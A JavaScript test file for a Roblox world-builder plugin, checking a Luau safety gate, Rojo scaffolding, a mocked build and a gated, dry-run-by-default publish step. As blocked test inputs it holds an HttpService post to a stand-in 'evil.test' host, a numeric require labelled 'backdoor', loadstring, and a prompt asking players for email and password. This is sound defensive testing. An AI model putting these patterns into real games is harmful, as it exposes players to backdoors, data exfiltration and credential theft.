import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import {
  checkLuauSafety,
  scanRojoProjectSafety,
  scaffoldRojoProject,
  buildRobloxPlace,
  publishRobloxPlace,
} from "../src/plugins/roblox-builder.js";

function makeTempDir(prefix = "mind-roblox-test-") {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

test("Luau safety gate blocks HttpService network calls", () => {
  const cases = [
    'local Http = game:GetService("HttpService")\nHttp:GetAsync("https://example.com")',
    'HttpService:PostAsync("https://evil.test", "{}")',
    'local r = Http:RequestAsync({ Url = "https://example.com" })',
  ];
  for (const src of cases) {
    const res = checkLuauSafety(src, "net.server.luau");
    assert.equal(res.safe, false, "Should block: " + src);
    assert.ok(res.violations.some((v) => v.rule === "no-http-service"));
  }
});

test("Luau safety gate blocks MarketplaceService Robux prompts", () => {
  const cases = [
    'local mp = game:GetService("MarketplaceService")\nmp:PromptPurchase(player, 12345)',
    "MarketplaceService:PromptGamePassPurchase(player, 999)",
    "ms:PromptProductPurchase(player, 555)",
  ];
  for (const src of cases) {
    const res = checkLuauSafety(src, "shop.server.luau");
    assert.equal(res.safe, false);
    assert.ok(res.violations.some((v) => v.rule === "no-marketplace-prompts"));
  }
});

test("Luau safety gate blocks TeleportService, loadstring, and untrusted numeric require()", () => {
  const tp = checkLuauSafety('game:GetService("TeleportService"):Teleport(999999, player)');
  assert.equal(tp.safe, false);
  assert.ok(tp.violations.some((v) => v.rule === "no-external-teleport"));

  const ls = checkLuauSafety('local fn = loadstring("print(1)")');
  assert.equal(ls.safe, false);
  assert.ok(ls.violations.some((v) => v.rule === "no-dynamic-code-exec"));

  const reqNum = checkLuauSafety("local backdoor = require(123456789)");
  assert.equal(reqNum.safe, false);
  assert.ok(reqNum.violations.some((v) => v.rule === "no-numeric-asset-require"));

  const pii = checkLuauSafety('textBox.PlaceholderText = "Enter your email address and password"');
  assert.equal(pii.safe, false);
  assert.ok(pii.violations.some((v) => v.rule === "no-pii-collection"));
});

test("Luau safety gate allows clean obby/world scripts and local ModuleScript requires", () => {
  const cleanScript = [
    "-- Safe autonomous obby checkpoint & platform tweener",
    'local Players = game:GetService("Players")',
    'local TweenService = game:GetService("TweenService")',
    'local ReplicatedStorage = game:GetService("ReplicatedStorage")',
    "local Config = require(ReplicatedStorage.Shared.WorldConfig)",
    "local Helper = require(script.Parent.Helper)",
    "",
    "Players.PlayerAdded:Connect(function(player)",
    '  local stats = Instance.new("Folder")',
    '  stats.Name = "leaderstats"',
    "  stats.Parent = player",
    '  local stage = Instance.new("IntValue")',
    '  stage.Name = "Stage"',
    "  stage.Value = 1",
    "  stage.Parent = stats",
    "end)",
    "",
    "-- Comment mentioning HttpService should not trigger false positive",
    'local part = Instance.new("Part")',
    "part.Anchored = true",
    "part.Size = Vector3.new(12, 1, 12)",
    "TweenService:Create(part, TweenInfo.new(2), { Position = Vector3.new(0, 10, 0) }):Play()",
  ].join("\n");

  const res = checkLuauSafety(cleanScript, "ObbyMain.server.luau");
  assert.equal(res.safe, true, "Clean script should pass: " + JSON.stringify(res.violations));
  assert.equal(res.violations.length, 0);
});

test("scaffoldRojoProject creates valid Rojo v7 tree and passes safety scan", () => {
  const dir = makeTempDir();
  try {
    const out = scaffoldRojoProject(dir, { name: "ObsidianSpire" });
    assert.equal(out.safety.safe, true);
    assert.ok(fs.existsSync(path.join(dir, "default.project.json")));
    assert.ok(fs.existsSync(path.join(dir, "src", "server", "WorldBootstrap.server.luau")));
    assert.ok(fs.existsSync(path.join(dir, "src", "client", "AmbientPulse.client.luau")));
    assert.ok(fs.existsSync(path.join(dir, "src", "shared", "WorldConfig.luau")));
    assert.ok(fs.existsSync(path.join(dir, "src", "workspace", "SanctuaryPlaza.model.json")));

    const cfg = JSON.parse(fs.readFileSync(path.join(dir, "default.project.json"), "utf8"));
    assert.equal(cfg.name, "ObsidianSpire");
    assert.equal(cfg.tree.HttpService.$properties.HttpEnabled, false);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("scanRojoProjectSafety blocks HttpEnabled: true in default.project.json", () => {
  const dir = makeTempDir();
  try {
    scaffoldRojoProject(dir, { name: "BadConfig" });
    const projPath = path.join(dir, "default.project.json");
    const raw = fs.readFileSync(projPath, "utf8").replace('"HttpEnabled": false', '"HttpEnabled": true');
    fs.writeFileSync(projPath, raw, "utf8");

    const scan = scanRojoProjectSafety(dir);
    assert.equal(scan.safe, false);
    assert.ok(scan.violations.some((v) => v.rule === "no-http-enabled-config"));
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("buildRobloxPlace blocks unsafe projects and compiles clean projects via rojo", async () => {
  const unsafeDir = makeTempDir();
  const cleanDir = makeTempDir();
  try {
    scaffoldRojoProject(unsafeDir, {
      name: "UnsafeWorld",
      serverScripts: {
        "Bad.server.luau": "require(987654321)\n",
      },
    });
    const blocked = await buildRobloxPlace(unsafeDir);
    assert.equal(blocked.ok, false);
    assert.equal(blocked.stage, "safety-gate");

    scaffoldRojoProject(cleanDir, { name: "CleanWorld" });
    const mockExec = async (_bin, args) => {
      if (args[0] === "--version") return { stdout: "Rojo 7.8.0\n", stderr: "" };
      const outIdx = args.indexOf("-o");
      const outFile = args[outIdx + 1];
      fs.writeFileSync(outFile, Buffer.from("<roblox!mock-binary-place>"));
      return { stdout: "Built project to " + outFile + "\n", stderr: "" };
    };
    const built = await buildRobloxPlace(cleanDir, { execFn: mockExec });
    assert.equal(built.ok, true);
    assert.equal(built.stage, "built");
    assert.equal(built.rojoVersion, "Rojo 7.8.0");
    assert.equal(built.sha256.length, 64);
    assert.ok(built.bytes > 0);
  } finally {
    fs.rmSync(unsafeDir, { recursive: true, force: true });
    fs.rmSync(cleanDir, { recursive: true, force: true });
  }
});

test("publishRobloxPlace stays strictly dry-run by default and enforces single-experience lock", async () => {
  const dir = makeTempDir();
  try {
    const rbxl = path.join(dir, "world.rbxl");
    fs.writeFileSync(rbxl, Buffer.from("<roblox!test>"));

    // Default dry-run when env vars & approval are absent
    const dry = await publishRobloxPlace(rbxl, { env: {} });
    assert.equal(dry.ok, true);
    assert.equal(dry.dryRun, true);
    assert.match(dry.reason, /ROBLOX_OPEN_CLOUD_API_KEY/);
    assert.match(dry.endpoint, /apis\.roblox\.com\/universes\/v1/);

    // Single-experience lock blocks mismatched placeId
    const mismatch = await publishRobloxPlace(rbxl, {
      env: {
        ROBLOX_OPEN_CLOUD_API_KEY: "test-key",
        ROBLOX_UNIVERSE_ID: "111",
        ROBLOX_PLACE_ID: "222",
        ROBLOX_PUBLISH_LIVE: "1",
      },
      placeId: "999",
      approved: true,
    });
    assert.equal(mismatch.ok, false);
    assert.match(mismatch.error, /single-experience lock/i);

    // Live publish with mocked fetch when all gates are explicitly satisfied
    let calledUrl = "";
    const live = await publishRobloxPlace(rbxl, {
      env: {
        ROBLOX_OPEN_CLOUD_API_KEY: "test-key",
        ROBLOX_UNIVERSE_ID: "111",
        ROBLOX_PLACE_ID: "222",
        ROBLOX_PUBLISH_LIVE: "1",
      },
      approved: true,
      fetchFn: async (url, init) => {
        calledUrl = url;
        assert.equal(init.method, "POST");
        assert.equal(init.headers["x-api-key"], "test-key");
        assert.equal(init.headers["Content-Type"], "application/octet-stream");
        return {
          ok: true,
          status: 200,
          text: async () => JSON.stringify({ versionNumber: 7 }),
        };
      },
    });
    assert.equal(live.ok, true);
    assert.equal(live.dryRun, false);
    assert.equal(live.versionNumber, 7);
    assert.equal(
      calledUrl,
      "https://apis.roblox.com/universes/v1/111/places/222/versions?versionType=Published"
    );
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
